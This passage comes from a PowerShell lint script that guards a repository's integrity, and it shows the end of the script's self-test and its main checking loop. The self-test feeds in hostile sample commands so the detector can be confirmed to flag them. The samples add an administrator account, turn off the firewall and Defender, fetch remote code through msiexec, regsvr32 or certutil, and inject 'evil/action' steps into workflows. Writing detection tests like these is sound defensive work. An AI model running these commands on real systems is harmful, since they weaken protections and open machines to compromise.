    T '.gitattributes may say -text and nothing else' ((Get-AttributeDefect '*.bat -text') -eq '' -and (Get-AttributeDefect 'ThreatLists/*.txt -text') -eq '' -and (Get-AttributeDefect '# note') -eq '' -and (Get-AttributeDefect '') -eq '' -and (Get-AttributeDefect '*.ps1 filter=x') -ne '' -and (Get-AttributeDefect 'tools/x.ps1 linguist-generated') -ne '' -and (Get-AttributeDefect '*.bat -text export-ignore') -ne '' -and (Get-AttributeDefect '*.ps1 -diff') -ne '' -and (Get-AttributeDefect '* text=auto eol=lf') -ne '') ''

    T 'a downloader called by its full path, or through cmd /c, is a door' ((D 'tools/x.ps1' 'C:\Windows\System32\curl.exe $u') -match 'reaches the network' -and (D 'tools/x.ps1' 'cmd /c curl -s $u') -ne '' -and (D 'tools/x.ps1' 'cmd.exe /c "certutil -urlcache -f $u x"') -ne '' -and (D 'tools/x.ps1' 'cmd /c ver') -eq '' -and (D 'tools/x.ps1' 'Start-Process notepad.exe -ArgumentList "socket.txt"') -eq '') ''
    T 'a ping through .NET is a door; an address list and an address family are not' ((D 'tools/x.ps1' '[System.Net.NetworkInformation.Ping]::new().Send($h)') -match 'reaches the network' -and (D 'tools/x.ps1' '[System.Net.IPAddress[]]$a = @(); $f = [System.Net.Sockets.AddressFamily]::InterNetwork') -eq '') (D 'tools/x.ps1' '[System.Net.IPAddress[]]$a = @(); $f = [System.Net.Sockets.AddressFamily]::InterNetwork')
    T 'a module named outright is not run-text whatever its other arguments; one worked out at run time is' ((D 'tools/x.ps1' 'Import-Module -Name Defender -ErrorAction $ea') -eq '' -and (D 'tools/x.ps1' 'Import-Module -Name $m') -ne '' -and (D 'tools/x.ps1' 'ipmo (Join-Path $d x)') -ne '') ''
    T 'a .json file is on the list or it is not here' ((Get-KindDefect '.claude/launch.json') -eq '' -and (Get-KindDefect '.claude/settings.json') -match 'not on the list' -and (Get-KindDefect '.vscode/tasks.json') -ne '' -and (Get-KindDefect '.devcontainer/devcontainer.json') -ne '' -and (Get-KindDefect 'package.json') -ne '') ''
    # 7. what the review of the third version walked through
    $hid = ($good -replace "`r", '').Replace("      - name: checkout, name first`n", "      - name: 'x`nrun: |`n          y'`n        uses: evil/action@main`n      - name: checkout, name first`n")
    T 'a quote left open, with run: at the left margin inside it, cannot hide the lines after it' (($hid -ne ($good -replace "`r", '')) -and ((@(Get-WorkflowDefects $hid) -join ' / ') -match 'opens a quote and does not close it') -and ((@(Get-WorkflowDefects $hid) -join ' / ') -match 'not one of the keys a workflow has at its left margin')) (@(Get-WorkflowDefects $hid) -join ' / ')
    T 'a quoted value closed on its line is accepted, with a note after it too' ((W '      - name: checkout, name first' "      - name: 'checkout, name first'  # note") -eq '' -and (W '      - name: checkout, name first' '      - name: "checkout: name first"') -eq '') (W '      - name: checkout, name first' "      - name: 'checkout, name first'  # note")
    T 'a value holding a second quote is refused' ((W '      - name: checkout, name first' "      - name: 'a' 'b") -match 'opens a quote') ''
    $onList = @('pull_request_target', 'issue_comment', 'workflow_run', 'pull_request')
    T 'the triggers written as a list are refused, whatever they name' (@($onList | Where-Object { (W '  pull_request:' ('  - ' + $_)) -notmatch 'a list item is allowed under' }).Count -eq 0) (W '  pull_request:' '  - pull_request_target')
    T 'a list under branches: or paths: is accepted, quoted or not' ((W '  pull_request:' "  pull_request:`n    branches:`n      - main`n    paths:`n      - 'tools/**'`n      - doze_sec.bat") -eq '') (W '  pull_request:' "  pull_request:`n    branches:`n      - main`n    paths:`n      - 'tools/**'`n      - doze_sec.bat")
    T 'a list item after another key has come between is refused' ((W '  pull_request:' "  pull_request:`n    branches:`n    paths:`n  push:`n      - main") -match 'a list item is allowed under') ''
    $dl2 = @('sudo apt-get -y install nmap', 'pip -q install x', 'git -c a=b clone https://x.example/y', 'git -C sub fetch origin pull/1/head', 'curl\', '(New-Object Net.WebClient).DownloadData("https://x")', 'eval "$(jq -r .pull_request.title $GITHUB_EVENT_PATH)"', 'npm --silent ci', 'docker --debug run x')
    T 'an option between a program and its verb hides neither; nor does a line carried on' (@($dl2 | Where-Object { (Get-FetchDefect ('          ' + $_)) -eq '' }).Count -eq 0) (($dl2 | Where-Object { (Get-FetchDefect ('          ' + $_)) -eq '' }) -join ' | ')
    $quiet2 = @('          git -c core.quotepath=off ls-files', '          git diff --name-only', '          pip --version', '          $installed = $true', '          git log -1 --format=%H')
    T 'the wider download rule stays quiet on ordinary lines' (@($quiet2 | Where-Object { (Get-FetchDefect $_) -ne '' }).Count -eq 0) (($quiet2 | Where-Object { (Get-FetchDefect $_) -ne '' }) -join ' | ')
    $weak2 = @('net user evil P4ss /add', 'net.exe localgroup administrators evil /add', 'netsh advfirewall set allprofiles state off', 'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f', "Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender' -Name DisableAntiSpyware -Value 1")
    T 'a stock program told to add an account, change the firewall or write a Defender policy value is a protection change' (@($weak2 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'plant harness only' }).Count -eq 0) (($weak2 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'plant harness only' }) -join ' | ')
    $read2 = @('reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender"', 'netsh advfirewall show allprofiles', 'net user', "Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender'", 'netsh interface portproxy show all')
    T 'the same programs asked only to read are not' (@($read2 | Where-Object { (D 'tools/x.ps1' $_) -ne '' }).Count -eq 0) (($read2 | Where-Object { (D 'tools/x.ps1' $_) -ne '' }) -join ' | ')
    $net2 = @('New-WebServiceProxy -Uri https://x', 'Send-MailMessage -To a -From b -SmtpServer c', 'Invoke-Command -ComputerName srv { hostname }', 'msiexec /i https://x.example/a.msi /qn', 'regsvr32 /s /n /u /i:https://x.example/a.sct scrobj.dll')
    T 'more ways of reaching another computer are doors' (@($net2 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'reaches the network' }).Count -eq 0) (($net2 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'reaches the network' }) -join ' | ')
    $run2 = @('[ scriptblock ]::Create($t).Invoke()', '[System.Management.Automation.Language.Parser]::ParseInput($t, [ref]$a, [ref]$b).GetScriptBlock().Invoke()', '$ExecutionContext.InvokeCommand.ExpandString($t)')
    T 'more ways of running text as code are doors' (@($run2 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'runs text as code' }).Count -eq 0) (($run2 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'runs text as code' }) -join ' | ')
    T 'a door whose name holds a bar is still reported whole, with its line' ((@(Get-DoorDefects -Path 'tools/x.ps1' -Doors @('runtext|Import-Module $a|$b|7')) -join '') -match '\Aline 7: Import-Module \$a/\$b runs text as code') (@(Get-DoorDefects -Path 'tools/x.ps1' -Doors @('runtext|Import-Module $a|$b|7')) -join '')
    T 'a batch file is on the list or it is not here' ((Get-KindDefect 'doze_sec.bat') -eq '' -and (Get-KindDefect 'doze_sec_noAdmin.bat') -eq '' -and (Get-KindDefect 'tools/helper.cmd') -match 'batch file that is not on the list' -and (Get-KindDefect 'tools/doze_sec.bat') -match 'not on the list' -and (Get-KindDefect 'x.bat') -match 'not on the list') ''

    # 8. what the review of THAT fix walked through
    $N = '      - name: checkout, name first'
    $sp = @("      - name:  'x", '      - name:  {a: b}', '      - name:  &a x', '      - name:  [a]', '      - name:   x', '      - name: -x', '      - name: ~x')
    T 'a value that starts with a second space (or any character no value here starts with) is refused: every other value test reads from the first character' (@($sp | Where-Object { (W $N $_) -notmatch 'starts with a character no value here starts with' }).Count -eq 0) (($sp | Where-Object { (W $N $_) -notmatch 'starts with a character no value here starts with' }) -join ' | ')
    T 'a double quote left open is refused like a single one' ((W $N '      - name: "x') -match 'opens a quote' -and (W $N "      - name: 'x") -match 'opens a quote') (W $N '      - name: "x')
    T 'the flow forms with two spaces before them are refused' ((W '    steps:' '    steps:  [{uses: evil/action@main}]') -match 'no value here starts with' -and (W '  pull_request:' '  pull_request:  {types: [opened]}') -match 'no value here starts with') ''
    T 'branches: with a value on its own line opens no list' ((W '  pull_request:' "  pull_request:`n    branches: main`n      - x") -match 'a list item is allowed under') (W '  pull_request:' "  pull_request:`n    branches: main`n      - x")
    T 'a list under on: is refused even when its first item is named paths:' ((W '  pull_request:' "  - paths:`n  - pull_request_target") -match "under 'on:' nothing is written as a list item" -and (W '  pull_request:' "  - paths:`n  - pull_request_target") -match 'a list item is allowed under') (W '  pull_request:' "  - paths:`n  - pull_request_target")
    $P1 = '          persist-credentials: false  # no token left on disk'
    T 'persist-credentials written twice, or with: written twice, is refused: YAML keeps the last' ((W $P1 ($P1 + "`n          persist-credentials: true")) -match 'leaves the job''s token' -and (W $P1 ($P1 + "`n        with:`n          fetch-depth: 1")) -match 'leaves the job''s token') (W $P1 ($P1 + "`n        with:`n          fetch-depth: 1"))
    $dl3 = @('git -c "a b" clone x', 'pip3.11 install x', 'python -m pip download x', 'pipx install x', 'wget\', 'wget https://x', '$c = New-Object Net.WebClient', '[Net.Http.HttpClient]::new()', '$w.DownloadData($u)')
    T 'each further way of fetching is refused by itself' (@($dl3 | Where-Object { (Get-FetchDefect ('          ' + $_)) -eq '' }).Count -eq 0) (($dl3 | Where-Object { (Get-FetchDefect ('          ' + $_)) -eq '' }) -join ' | ')
    $weak3 = @('netsh advfirewall reset', 'netsh advfirewall import x.wfw', 'netsh -f x.txt', 'net users evil P /add', 'net user administrator /active:yes', 'cmd /c net user x y /add', 'reg add "HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\StandardProfile" /v EnableFirewall /d 0 /f', 'reg import x.reg', "New-Item 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions'", "Set-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\WindowsFirewall\DomainProfile' EnableFirewall 0")
    T 'each further way of changing an account, the firewall or a Defender policy is a protection change' (@($weak3 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'plant harness only' }).Count -eq 0) (($weak3 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'plant harness only' }) -join ' | ')
    $net3 = @('Enter-PSSession srv01', 'New-PSSession srv01', 'Invoke-Command -Com srv { 1 }', 'Get-WmiObject Win32_Process -ComputerName srv', 'Get-CimInstance Win32_Process -CimSession $s', 'msiexec /i $u /qn', 'msiexec /i \\srv\share\a.msi')
    T 'each further way of reaching another computer is a door' (@($net3 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'reaches the network' }).Count -eq 0) (($net3 | Where-Object { (D 'tools/x.ps1' $_) -notmatch 'reaches the network' }) -join ' | ')
    $read3 = @('Get-CimInstance Win32_Process', 'Get-WmiObject Win32_Service -Filter "Name=''x''"', 'msiexec /fup {GUID} /qn', 'net accounts', 'reg query HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy')
    T 'the same commands used on this PC, to read, are not' (@($read3 | Where-Object { (D 'tools/x.ps1' $_) -ne '' }).Count -eq 0) (($read3 | Where-Object { (D 'tools/x.ps1' $_) -ne '' }) -join ' | ')

    # 9. the hole a check against a real YAML parser found in THAT fix
    $B = "  pull_request:`n    branches: "
    $br = @("[main, 'a", '[main, "a', '[main', '[main, {a: b}]', '[main, &x b]', '[main, *x]', '[main, !!str c]', '[main,dev]', '[ main ]', '[]', "['main']")
    T 'a bracket list under branches: is closed on its line and holds plain names, or it is refused' (@($br | Where-Object { (W '  pull_request:' ($B + $_)) -notmatch 'starts or ends with something YAML acts on' }).Count -eq 0) (($br | Where-Object { (W '  pull_request:' ($B + $_)) -notmatch 'starts or ends with something YAML acts on' }) -join ' | ')
    T 'the plain bracket lists are accepted' ((W '  pull_request:' ($B + '[main]')) -eq '' -and (W '  pull_request:' ($B + '[main, release/*]  # both')) -eq '') (W '  pull_request:' ($B + '[main, release/*]  # both'))
    $odd = @('     run: |', ' run: |', '   run: x', '      run: |', '    run: |')
    T 'run: at a column no step is written at is refused, whatever led there (it would make the lines after it a script body to this check)' (@($odd | Where-Object { (W $R ($R + "`n" + $_ + "`n                 x")) -notmatch 'is not a place that key has' }).Count -eq 0) (($odd | Where-Object { (W $R ($R + "`n" + $_ + "`n                 x")) -notmatch 'is not a place that key has' }) -join ' | ')
    T 'branches: under an action''s with:, and persist-credentials at a job''s level, are refused' ((W $P1 ($P1 + "`n          branches: x")) -match 'is not a place that key has' -and (W '    steps:' "    persist-credentials: false`n    steps:") -match 'is not a place that key has') (W $P1 ($P1 + "`n          branches: x"))
    $take = ($good -replace "`r", '').Replace("  pull_request:`n", "  pull_request:`n    branches: [main, 'a`nname: q`n run: |`n      b']`n  pull_request_target:`n")
    T 'the takeover a real YAML parser read (an open quote in a bracket list, then run: at column 1) is refused' (($take -ne ($good -replace "`r", '')) -and (@(Get-WorkflowDefects $take) -join ' / ') -match 'starts or ends with something YAML acts on' -and (@(Get-WorkflowDefects $take) -join ' / ') -match 'is not a place that key has') (@(Get-WorkflowDefects $take) -join ' / ')

    if ($fails) { Write-Output "[FAIL] $fails lint_repo_integrity self-test expectation(s) unmet"; exit 1 }
    Write-Output '[OK] lint_repo_integrity self-test: an unknown file kind, binary content, a hidden character, a link, an unpinned or foreign action, a write permission, an unsafe trigger or expression, a kept credential, a CI download and a new network or run-text call each fail for their own reason; the ordinary forms pass.'
    exit 0
}

# --- The run -------------------------------------------------------------------

if (-not $Root) { $Root = Split-Path -Parent $PSScriptRoot }
$Root = (Resolve-Path -LiteralPath $Root).Path

# Git's own list: the path, and the mode, of every tracked file. Without it
# nothing is checked, and that is said -- never a pass.
$index = $null
try {
    Push-Location -LiteralPath $Root
    try { $index = @(& git ls-files -s 2>$null); $rc = $LASTEXITCODE } finally { Pop-Location }
} catch { $rc = -1 }
if ($rc -ne 0 -or $null -eq $index -or $index.Count -eq 0) {
    Write-Output '[FAIL] lint_repo_integrity: git did not list the tracked files, so nothing was checked.'
    exit 1
}

$defects = New-Object System.Collections.Generic.List[string]
$files = 0; $workflows = 0; $scripts = 0
$doorUse = @{}
foreach ($row in $index) {
    $m = [regex]::Match([string]$row, '\A(\d{6}) [0-9a-f]+ \d+\t(.+)\z')
    if (-not $m.Success) { $defects.Add('an index line this lint cannot read: ' + $row); continue }
    $mode = [string]$m.Groups[1].Value
    $rel = [string]$m.Groups[2].Value
    $files++
    $d = Get-ModeDefect $mode
    if ($d) { $defects.Add($rel + ': ' + $d); continue }
    $d = Get-KindDefect $rel
    if ($d) { $defects.Add($rel + ': ' + $d) }
    $full = Join-Path $Root ($rel -replace '/', [IO.Path]::DirectorySeparatorChar)
    $bytes = $null
    try { $bytes = [System.IO.File]::ReadAllBytes($full) }
    catch { $defects.Add($rel + ': could not be read, so it was not checked (' + $_.Exception.GetType().Name + ')'); continue }
    $cd = Get-ContentDefects $bytes
    foreach ($x in @($cd)) { $defects.Add($rel + ': ' + $x) }
    if (@($cd).Count) { continue }
    $text = (New-Object System.Text.UTF8Encoding($false)).GetString($bytes)
    if ($rel -cmatch '\A\.github/workflows/[^/]+\.yml\z') {
        $workflows++
        $wd = Get-WorkflowDefects $text
        foreach ($x in @($wd)) { $defects.Add($rel + ': ' + $x) }
    }
    if ($rel -ceq '.gitattributes') {
        $ln = 0
        foreach ($l in ($text -split "`r?`n")) {
            $ln++
            $ga = Get-AttributeDefect $l
            if ($ga) { $defects.Add($rel + ': line ' + $ln + ': ' + $ga) }
        }
    }
    if ($rel -cmatch '\A\.github/ci/') {
        $ln = 0
        foreach ($l in ($text -split "`r?`n")) {
            $ln++
            if ($rel -cmatch '\.ps1\z') { break }
            $fd = Get-FetchDefect $l
            if ($fd) { $defects.Add($rel + ': line ' + $ln + ': ' + $fd) }
        }
    }
    if ($rel -cmatch '\.ps1\z') {
        $scripts++
        $perr = $null; $ptok = $null
        $ast = [System.Management.Automation.Language.Parser]::ParseInput($text, [ref]$ptok, [ref]$perr)
        $doors = Get-ScriptDoors $ast
        foreach ($x in @($doors)) { $doorUse[($rel + '|' + (([string]$x) -split '\|')[0])] = $true }
        $dd = Get-DoorDefects -Path $rel -Doors @($doors)
        foreach ($x in @($dd)) { $defects.Add($rel + ': ' + $x) }
    }
}

# A list entry nothing uses is a door left open: for a new file of that name,
# or for a call added later to a file that no longer needs one. It also proves
# the reading above SAW each door -- a scanner that finds nothing passes
# everything.
foreach ($pair in @(@{ L = $script:NetworkFiles; K = 'network' }, @{ L = $script:SocketFiles; K = 'socket' }, @{ L = $script:RunTextFiles; K = 'runtext' }, @{ L = $script:LookupFiles; K = 'lookup' }, @{ L = $script:NetCodeFiles; K = 'netcode' })) {
    foreach ($f in @($pair.L)) {
        if (-not $doorUse.ContainsKey($f + '|' + $pair.K)) {
            $defects.Add("the list in this lint lets '" + $f + "' use the " + $pair.K + ' door, and no such call was found in it (or the file is gone): remove it from the list')
        }
    }
}
if ($workflows -eq 0) { $defects.Add('no workflow file was found under .github/workflows, so the workflow rules checked nothing') }

if ($defects.Count) {
    foreach ($d in $defects) { Write-Output ('[FAIL] ' + $d) }
    Write-Output ('[FAIL] lint_repo_integrity: ' + $defects.Count + ' defect(s) in ' + $files + ' tracked file(s).')
    exit 1
}
Write-Output ('[OK] lint_repo_integrity: ' + $files + ' tracked file(s) are all text of a known kind with no binary content, hidden character, link or submodule; ' + $workflows + ' workflow(s) use only pinned GitHub actions with a read-only token; ' + $scripts + ' PowerShell file(s) reach the network or run text as code only from the listed files.')
exit 0
